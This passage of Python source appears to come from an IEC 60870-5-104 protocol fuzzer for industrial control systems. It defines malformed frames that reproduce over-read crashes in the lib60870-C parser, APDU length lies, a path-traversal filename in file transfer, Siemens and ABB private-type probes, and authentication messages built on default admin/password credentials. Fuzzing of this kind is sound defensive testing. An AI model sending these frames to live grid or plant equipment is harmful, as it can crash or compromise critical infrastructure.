                        math=lambda x: min(x + 4, 0xFF),
                    ),
                    # Bit 0 of the first control octet must be 0 (I-format); the
                    # 15-bit N(S)/N(R) are far outside any window.
                    Word("send_seq", 0xFFFE, endian="<", fuzzable=True),
                    Word("recv_seq", 0xFFFE, endian="<", fuzzable=True),
                    Block(
                        "asdu_block",
                        children=(
                            SmartBytes(
                                "payload",
                                b"\x01\x01\x06\x00\x01\x00\x01\x00\x00\x01",
                                max_len=245,
                                fuzzable=True,
                            ),
                        ),
                    ),
                ),
            )
        )

    def _add_cve_regression_requests(self):
        """Real lib60870-C 2.4.0 parser crashes (CISA ICSA-26-211-11).

        These target server-side ASDU parsing paths that the general ASDU
        corpus does not systematically reach:

        - CVE-2026-63033 (CWE-125): an I-format ASDU whose VSQ object-count is
          declared larger than the ASDU body actually holds, so
          InformationObject_ParseObjectAddress reads past the buffer.
        - CVE-2026-61893 (CWE-125): TypeID 104 (C_TS_NA_1, test command) with
          an inflated object count, so TestCommand_getFromBuffer over-reads.

        Also closes an audit gap: create_apci_i_format_header() derives the
        APCI length from a Size() over asdu_block (math=x+4) that AUTO-CORRECTS,
        and the U/S-format length bytes are fuzzable=False, so the shared ASDU
        corpus can never desync the APDU length. IEC104_APDU_Length_Lie is a
        dedicated request that makes the I-format APDU length an explicit
        boundary field able to declare MORE or LESS than the real frame length,
        without perturbing the valid-frame corpus the stateful I/S/U flow relies
        on. It mirrors the bad_length=0xFF length-lie in IEC104_Attack_Patterns.

        Each request is gated by its own advertised group so --enable/--disable
        can target it in isolation.
        """
        common_address = self.config.get_option("common_address", 1)

        # VSQ object-count declared larger than the body holds (CVE-2026-63033).
        # The APCI length auto-corrects to the true body size, so the frame is
        # well-formed at the APCI layer and the ASDU parser is reached; only the
        # VSQ lies. One 4-byte single-point object is present while the VSQ
        # claims up to 0x7F objects (both SQ=0 and SQ=1 encodings).
        if self.is_request_enabled("IEC104_VSQ_Overflow"):
            self.session.connect(
                Request(
                    "IEC104_VSQ_Overflow",
                    children=(
                        create_apci_i_format_header("apci"),
                        Block(
                            "asdu_block",
                            children=(
                                Byte("type_id", ASDU_Types.M_SP_NA_1, fuzzable=False),
                                Group(
                                    "vsq_count",
                                    values=[
                                        bytes([n]) for n in (0x02, 0x05, 0x0F, 0x7F, 0x82, 0xFF)
                                    ],
                                ),
                                Word(
                                    "cot",
                                    CauseOfTransmission.SPONTANEOUS,
                                    endian="<",
                                    fuzzable=False,
                                ),
                                Word("ca", common_address, endian="<", fuzzable=False),
                                create_info_object_single_point(0x000001, 0x01),
                            ),
                        ),
                    ),
                )
            )

        # TypeID 104 (C_TS_NA_1) with an inflated object count (CVE-2026-61893).
        # One test-command info object is present while the VSQ over-declares,
        # so TestCommand_getFromBuffer walks past the ASDU body.
        if self.is_request_enabled("IEC104_TestCommand_Overflow"):
            self.session.connect(
                Request(
                    "IEC104_TestCommand_Overflow",
                    children=(
                        create_apci_i_format_header("apci"),
                        Block(
                            "asdu_block",
                            children=(
                                Byte("type_id", ASDU_Types.C_TS_NA_1, fuzzable=False),
                                Group(
                                    "vsq_count",
                                    values=[
                                        bytes([n]) for n in (0x02, 0x05, 0x0F, 0x7F, 0x82, 0xFF)
                                    ],
                                ),
                                Word(
                                    "cot",
                                    CauseOfTransmission.ACTIVATION,
                                    endian="<",
                                    fuzzable=False,
                                ),
                                Word("ca", common_address, endian="<", fuzzable=False),
                                create_info_object_test_command(0x000000, 0x55AA),
                            ),
                        ),
                    ),
                )
            )

        # I-format APDU length lie: declare more or less than the real frame
        # length. The real length of this frame is control(4) + asdu_header(6) +
        # single-point object(4) = 0x0E; the Group emits under-, at-, over- and
        # illegal (> 253) boundary values. The seq words and ASDU stay valid so
        # the desync is isolated to the length octet.
        if self.is_request_enabled("IEC104_APDU_Length_Lie"):
            self.session.connect(
                Request(
                    "IEC104_APDU_Length_Lie",
                    children=(
                        Static("start", b"\x68"),
                        Group(
                            "apdu_length",
                            values=[
                                bytes([n])
                                for n in (0x00, 0x01, 0x04, 0x0D, 0x0F, 0x40, 0x7F, 0xFE, 0xFF)
                            ],
                        ),
                        Word("send_seq", 0, endian="<", fuzzable=False),
                        Word("recv_seq", 0, endian="<", fuzzable=False),
                        Block(
                            "asdu_block",
                            children=(
                                create_asdu_header(
                                    ASDU_Types.M_SP_NA_1,
                                    cot=CauseOfTransmission.SPONTANEOUS,
                                    ca=common_address,
                                ),
                                create_info_object_single_point(0x000001, 0x01),
                            ),
                        ),
                    ),
                )
            )

    def _add_file_transfer_patterns(self):
        """Add comprehensive file transfer ASDU patterns (IEC104_File_Transfer)."""
        if not self.is_request_enabled("IEC104_File_Transfer"):
            return

        def file_msg(name, type_id, info_object):
            return create_complete_asdu_message(
                name, type_id, info_object, cot=CauseOfTransmission.FILE_TRANSFER
            )

        # File ready
        self.session.connect(
            file_msg(
                "FILE_Ready",
                ASDU_Types.F_FR_NA_1,
                create_info_object_file_ready(0x000000, 0x1234, "testfile.txt"),
            )
        )

        # Section ready
        self.session.connect(
            file_msg(
                "FILE_SectionReady",
                ASDU_Types.F_SR_NA_1,
                create_info_object_file_section(0x000000, 0x1234, 0x01, 0x01, "SR"),
            )
        )

        # Call file
        self.session.connect(
            file_msg(
                "FILE_CallFile",
                ASDU_Types.F_SC_NA_1,
                create_info_object_call_file(0x000000, 0x1234, 0x01, 0x02),
            )
        )

        # Last section
        self.session.connect(
            file_msg(
                "FILE_LastSection",
                ASDU_Types.F_LS_NA_1,
                create_info_object_file_section(0x000000, 0x1234, 0x01, 0x03, "LS"),
            )
        )

        # ACK file/section
        self.session.connect(
            file_msg(
                "FILE_Ack",
                ASDU_Types.F_AF_NA_1,
                create_info_object_file_section(0x000000, 0x1234, 0x01, 0x00),
            )
        )

        # File segment
        self.session.connect(
            file_msg(
                "FILE_Segment",
                ASDU_Types.F_SG_NA_1,
                create_info_object_file_segment(0x000000, 0x1234, 0x01, 0x01, b"X" * 100),
            )
        )

        # Directory
        self.session.connect(
            file_msg(
                "FILE_Directory",
                ASDU_Types.F_DR_TA_1,
                Block(
                    "info_object",
                    children=(
                        Bytes("ioa", (0x000000).to_bytes(3, "little"), size=3, fuzzable=True),
                        Word("nof", 0x1234, endian="<", fuzzable=True),
                        Bytes("lof", (1024).to_bytes(3, "little"), size=3, fuzzable=True),
                        Byte("sof", 0x00, fuzzable=True),
                        create_cp56time2a("time_tag"),
                    ),
                ),
            )
        )

        # Query log - Request archive file
        self.session.connect(
            file_msg(
                "FILE_QueryLog",
                ASDU_Types.F_SC_NB_1,
                Block(
                    "info_object",
                    children=(
                        Bytes(
                            "ioa",
                            (0x000000).to_bytes(3, "little"),
                            size=3,
                            fuzzable=True,
                        ),
                        create_cp56time2a("start_time"),
                        create_cp56time2a("end_time"),
                        SmartBytes("filename", b"archive.log\x00", max_len=255, fuzzable=True),
                    ),
                ),
            )
        )

        # File attack - Oversized filename
        self.session.connect(
            file_msg(
                "FILE_ATTACK_OversizedName",
                ASDU_Types.F_SC_NA_1,
                create_info_object_call_file(0x000000, 0x1234, 0x01, 0x02, b"A" * 200),
            )
        )

        # File attack - Invalid operations
        self.session.connect(
            file_msg(
                "FILE_ATTACK_InvalidOp",
                ASDU_Types.F_SG_NA_1,
                create_info_object_file_segment(0x000000, 0xFFFF, 0xFF, 0xFF, b"\xff" * 230),
            )
        )

        # File attack - Path traversal
        self.session.connect(
            file_msg(
                "FILE_ATTACK_PathTraversal",
                ASDU_Types.F_SC_NA_1,
                create_info_object_call_file(
                    0x000000, 0x1234, 0x01, 0x02, b"../" * 60 + b"testfile\x00"
                ),
            )
        )

        # File attack - Malformed segment (zero-length)
        self.session.connect(
            file_msg(
                "FILE_ATTACK_ZeroLength",
                ASDU_Types.F_SG_NA_1,
                create_info_object_file_segment(0x000000, 0x0000, 0x00, 0x00, b""),
            )
        )

        # File attack - Operation flood
        for i in range(10):
            self.session.connect(
                file_msg(
                    f"FILE_ATTACK_Flood_{i}",
                    ASDU_Types.F_FR_NA_1,
                    create_info_object_file_ready(0x000000, i, f"file{i}.tmp"),
                )
            )

    def _add_vendor_patterns(self):
        """Add vendor-specific attack patterns (IEC104_Vendor_Attacks)."""
        if not self.is_request_enabled("IEC104_Vendor_Attacks"):
            return

        # Siemens SICAM pattern 1
        self.session.connect(
            Request(
                "VENDOR_Siemens_SICAM_1",
                children=(
                    create_apci_i_format_header("apci"),
                    Block(
                        "asdu_block",
                        children=(
                            create_asdu_header(200),  # Private ASDU type
                            Block(
                                "info_object",
                                children=(
                                    Bytes(
                                        "ioa",
                                        (0x010000).to_bytes(3, "little"),
                                        size=3,
                                        fuzzable=True,
                                    ),
                                    SmartBytes(
                                        "sicam_data",
                                        b"SICAM\x00\x12\x34",
                                        max_len=250,
                                        fuzzable=True,
                                    ),
                                ),
                            ),
                        ),
                    ),
                ),
            )
        )

        # Siemens SICAM pattern 2
        self.session.connect(
            Request(
                "VENDOR_Siemens_SICAM_2",
                children=(
                    create_apci_i_format_header("apci"),
                    Block(
                        "asdu_block",
                        children=(
                            create_asdu_header(205),  # Private ASDU type
                            Block(
                                "info_object",
                                children=(
                                    Bytes(
                                        "ioa",
                                        (0x001000).to_bytes(3, "little"),
                                        size=3,
                                        fuzzable=True,
                                    ),
                                    DWord(
                                        "value",
                                        int.from_bytes(struct.pack("<f", 12345.67), "little"),
                                        endian="<",
                                        fuzzable=True,
                                    ),
                                ),
                            ),
                        ),
                    ),
                ),
            )
        )

        # ABB pattern 1
        self.session.connect(
            Request(
                "VENDOR_ABB_1",
                children=(
                    create_apci_i_format_header("apci"),
                    Block(
                        "asdu_block",
                        children=(
                            create_asdu_header(135),  # Private ASDU type
                            Block(
                                "info_object",
                                children=(
                                    Bytes(
                                        "ioa",
                                        (0x000001).to_bytes(3, "little"),
                                        size=3,
                                        fuzzable=True,
                                    ),
                                    Word("abb_param", 100, endian="<", fuzzable=True),
                                    SmartBytes(
                                        "abb_blob",
                                        b"ABB_BLOB" * 10,
                                        max_len=250,
                                        fuzzable=True,
                                    ),
                                ),
                            ),
                        ),
                    ),
                ),
            )
        )

        # ABB pattern 2
        self.session.connect(
            Request(
                "VENDOR_ABB_2",
                children=(
                    create_apci_i_format_header("apci"),
                    Block(
                        "asdu_block",
                        children=(
                            create_asdu_header(252),  # Private ASDU type
                            Block(
                                "info_object",
                                children=(
                                    Bytes(
                                        "ioa",
                                        (0x003000).to_bytes(3, "little"),
                                        size=3,
                                        fuzzable=True,
                                    ),
                                    DWord(
                                        "value",
                                        int.from_bytes(struct.pack("<f", 123.45), "little"),
                                        endian="<",
                                        fuzzable=True,
                                    ),
                                    Word("abb_code", 0x1234, endian="<", fuzzable=True),
                                ),
                            ),
                        ),
                    ),
                ),
            )
        )

        # Generic private ASDU range
        for i in range(0, 128, 16):  # Every 16th private ASDU
            self.session.connect(
                Request(
                    f"VENDOR_Private_{128 + i}",
                    children=(
                        create_apci_i_format_header("apci"),
                        Block(
                            "asdu_block",
                            children=(
                                create_asdu_header(128 + i),
                                Block(
                                    "info_object",
                                    children=(
                                        Bytes(
                                            "ioa",
                                            (0x000001 + i).to_bytes(3, "little"),
                                            size=3,
                                            fuzzable=True,
                                        ),
                                        SmartBytes(
                                            "private_data",
                                            b"\xff" * 5,
                                            max_len=250,
                                            fuzzable=True,
                                        ),
                                    ),
                                ),
                            ),
                        ),
                    ),
                )
            )

        # Boundary test - Maximum values
        self.session.connect(
            create_complete_asdu_message(
                "BOUNDARY_MaxValues",
                ASDU_Types.M_ME_NC_1,
                create_info_object_measured_float(0xFFFFFF, 1e38, 0xFF),
            )
        )

        # Boundary test - Minimum values
        self.session.connect(
            create_complete_asdu_message(
                "BOUNDARY_MinValues",
                ASDU_Types.M_ME_NC_1,
                create_info_object_measured_float(0x000001, -1e38, 0x00),
            )
        )

        # Boundary test - Reserved type
        self.session.connect(
            Request(
                "BOUNDARY_ReservedType",
                children=(
                    create_apci_i_format_header("apci"),
                    Block(
                        "asdu_block",
                        children=(
                            create_asdu_header(0),  # Reserved type
                            # Empty payload
                        ),
                    ),
                ),
            )
        )

        # Boundary test - Beyond range
        self.session.connect(
            Request(
                "BOUNDARY_BeyondRange",
                children=(
                    create_apci_i_format_header("apci"),
                    Block(
                        "asdu_block",
                        children=(
                            Byte("invalid_type", 0xFF, fuzzable=True),  # Maximum byte value (255)
                            Byte("vsq", 0x01, fuzzable=True),
                            Word("cot", 3, endian="<", fuzzable=True),
                            Word("ca", 1, endian="<", fuzzable=True),
                            # Empty payload
                        ),
                    ),
                ),
            )
        )

    def _add_iec62351_auth_patterns(self):
        """Add IEC 62351-5 authentication fuzzing patterns.

        IEC 62351-5 adds authentication to IEC 60870-5 protocols using:
        - COT 14: Authentication
        - COT 15: Maintenance of authentication session key
        - COT 16: Maintenance of user role and update key

        Authentication ASDUs use private type IDs 80-83:
        - 80 (S_AR_NA_1): Authentication request
        - 81 (S_AR_NA_1): Authentication response
        - 82 (S_KR_NA_1): Session key status request
        - 83 (S_KS_NA_1): Session key status response
        """
        if not self.is_request_enabled("IEC104_IEC62351_Auth"):
            return

        # Get credentials from options
        username = self.config.get_option("iec62351_username", "") or "admin"
        password = self.config.get_option("iec62351_password", "") or "password"

        # Authentication Request (ASDU type 80 - S_AR_NA_1)
        # Based on IEC 62351-5 authentication challenge/response
        self.session.connect(
            Request(
                "IEC62351_Auth_Request",
                children=(
                    create_apci_i_format_header("apci"),
                    Block(
                        "asdu_block",
                        children=(
                            Byte("type_id", 80, fuzzable=True),  # S_AR_NA_1
                            Byte("vsq", 0x01, fuzzable=True),
                            Word(
                                "cot",
                                CauseOfTransmission.AUTHENTICATION,
                                endian="<",
                                fuzzable=True,
                            ),
                            Word(
                                "ca",
                                self.config.get_option("common_address", 1),
                                endian="<",
                                fuzzable=True,
                            ),
                            Block(
                                "info_object",
                                children=(
                                    Bytes(
                                        "ioa",
                                        (0x000000).to_bytes(3, "little"),
                                        size=3,
                                        fuzzable=True,
                                    ),
                                    Byte("user_role", 0x01, fuzzable=True),  # Role ID
                                    Byte("sequence_number", 0x01, fuzzable=True),
                                    SmartString(
                                        "username",
                                        username,
                                        max_len=32,
                                        context=StringContext.CREDENTIAL,
                                    ),
                                    Byte("challenge_type", 0x01, fuzzable=True),  # HMAC-SHA256
                                    SmartBytes(
                                        "challenge",
                                        b"\x00" * 32,
                                        max_len=64,
                                        fuzzable=True,
                                    ),
                                ),
                            ),
                        ),
                    ),
                ),
            )
        )

        # Authentication Response with HMAC (ASDU type 81)
        self.session.connect(
            Request(
                "IEC62351_Auth_Response",
                children=(
                    create_apci_i_format_header("apci"),
                    Block(
                        "asdu_block",
                        children=(
                            Byte("type_id", 81, fuzzable=True),  # Authentication response
                            Byte("vsq", 0x01, fuzzable=True),
                            Word(
                                "cot",
                                CauseOfTransmission.AUTHENTICATION,
                                endian="<",
                                fuzzable=True,
                            ),
                            Word(
                                "ca",
                                self.config.get_option("common_address", 1),
                                endian="<",
                                fuzzable=True,
                            ),
                            Block(
                                "info_object",
                                children=(
                                    Bytes(
                                        "ioa",
                                        (0x000000).to_bytes(3, "little"),
                                        size=3,
                                        fuzzable=True,
                                    ),
                                    Byte("user_role", 0x01, fuzzable=True),
                                    Byte("sequence_number", 0x01, fuzzable=True),
                                    SmartString(
                                        "password_hmac",
                                        password,
                                        max_len=64,
                                        context=StringContext.CREDENTIAL,
                                    ),
                                ),
                            ),
                        ),
                    ),
                ),
            )
        )

        # Session Key Status Request (ASDU type 82 - S_KR_NA_1)
        self.session.connect(
            Request(
                "IEC62351_Key_Status_Request",
                children=(
                    create_apci_i_format_header("apci"),
                    Block(
                        "asdu_block",
                        children=(
                            Byte("type_id", 82, fuzzable=True),  # S_KR_NA_1
                            Byte("vsq", 0x01, fuzzable=True),
                            Word(
                                "cot",
                                CauseOfTransmission.MAINTENANCE_OF_AUTH_SESSION_KEY,
                                endian="<",
                                fuzzable=True,
                            ),
                            Word(
                                "ca",
                                self.config.get_option("common_address", 1),
                                endian="<",
                                fuzzable=True,
                            ),
                            Block(
                                "info_object",
                                children=(
                                    Bytes(
                                        "ioa",
                                        (0x000000).to_bytes(3, "little"),
                                        size=3,
                                        fuzzable=True,
                                    ),
                                    Byte("key_id", 0x01, fuzzable=True),
                                    Byte("key_status", 0x00, fuzzable=True),
                                ),
                            ),
                        ),
                    ),
                ),
            )
        )

        # Session Key Change (ASDU type 83 - S_KS_NA_1)
        self.session.connect(
            Request(
                "IEC62351_Key_Change",
                children=(
                    create_apci_i_format_header("apci"),
                    Block(
                        "asdu_block",
                        children=(
                            Byte("type_id", 83, fuzzable=True),  # S_KS_NA_1
                            Byte("vsq", 0x01, fuzzable=True),
                            Word(
                                "cot",
                                CauseOfTransmission.MAINTENANCE_OF_AUTH_SESSION_KEY,
                                endian="<",
                                fuzzable=True,
                            ),
                            Word(
                                "ca",
                                self.config.get_option("common_address", 1),
                                endian="<",
                                fuzzable=True,
                            ),
                            Block(
                                "info_object",
                                children=(
                                    Bytes(
                                        "ioa",
                                        (0x000000).to_bytes(3, "little"),
                                        size=3,
                                        fuzzable=True,
                                    ),
                                    Byte("key_id", 0x01, fuzzable=True),
                                    SmartString(
                                        "new_session_key",
                                        password,
                                        max_len=32,
                                        context=StringContext.CREDENTIAL,
                                    ),
                                    SmartBytes(
                                        "wrapped_key",
                                        b"\x00" * 64,
                                        max_len=128,
                                        fuzzable=True,
                                    ),
                                ),
                            ),
                        ),
                    ),
                ),
            )
        )

        # User Role Update (COT 16)
        self.session.connect(
            Request(
                "IEC62351_User_Role_Update",
                children=(
                    create_apci_i_format_header("apci"),
                    Block(
                        "asdu_block",
                        children=(
                            Byte("type_id", 80, fuzzable=True),  # Use auth request type
                            Byte("vsq", 0x01, fuzzable=True),
                            Word(
                                "cot",
                                CauseOfTransmission.MAINTENANCE_OF_USER_ROLE_AND_UPDATE_KEY,
                                endian="<",
                                fuzzable=True,
                            ),
                            Word(
                                "ca",
                                self.config.get_option("common_address", 1),
                                endian="<",
                                fuzzable=True,
                            ),
                            Block(
                                "info_object",
                                children=(
                                    Bytes(
                                        "ioa",
                                        (0x000000).to_bytes(3, "little"),
                                        size=3,
                                        fuzzable=True,
                                    ),
                                    Byte("user_role", 0xFF, fuzzable=True),  # Try max role (admin)
                                    Byte("operation", 0x01, fuzzable=True),  # Add/Update
                                    SmartString(
                                        "username",
                                        username,
                                        max_len=32,
                                        context=StringContext.CREDENTIAL,
                                    ),
                                    SmartString(
                                        "update_key",
                                        password,
                                        max_len=64,
                                        context=StringContext.CREDENTIAL,
                                    ),
                                ),
                            ),
                        ),
                    ),
                ),
            )
        )

        # Malformed Authentication (boundary testing)
        self.session.connect(
            Request(
                "IEC62351_Auth_Malformed",
                children=(
                    create_apci_i_format_header("apci"),
                    Block(
                        "asdu_block",
                        children=(
                            Byte("type_id", 80, fuzzable=True),
                            Byte("vsq", 0xFF, fuzzable=True),  # Invalid VSQ
                            Word(
                                "cot",
                                CauseOfTransmission.AUTHENTICATION,
                                endian="<",
                                fuzzable=True,
                            ),
                            Word("ca", 0xFFFF, endian="<", fuzzable=True),  # Invalid CA
                            Block(
                                "info_object",
                                children=(
                                    Bytes(
                                        "ioa",
                                        (0xFFFFFF).to_bytes(3, "little"),
                                        size=3,
                                        fuzzable=True,
                                    ),
                                    SmartBytes(
                                        "malformed_auth",
                                        b"\xff" * 128,
                                        max_len=250,
                                        fuzzable=True,
                                    ),
                                ),
                            ),
                        ),
                    ),
                ),
            )
        )


# Alias for compatibility
IEC104EnhancedFuzzer = IEC104Fuzzer
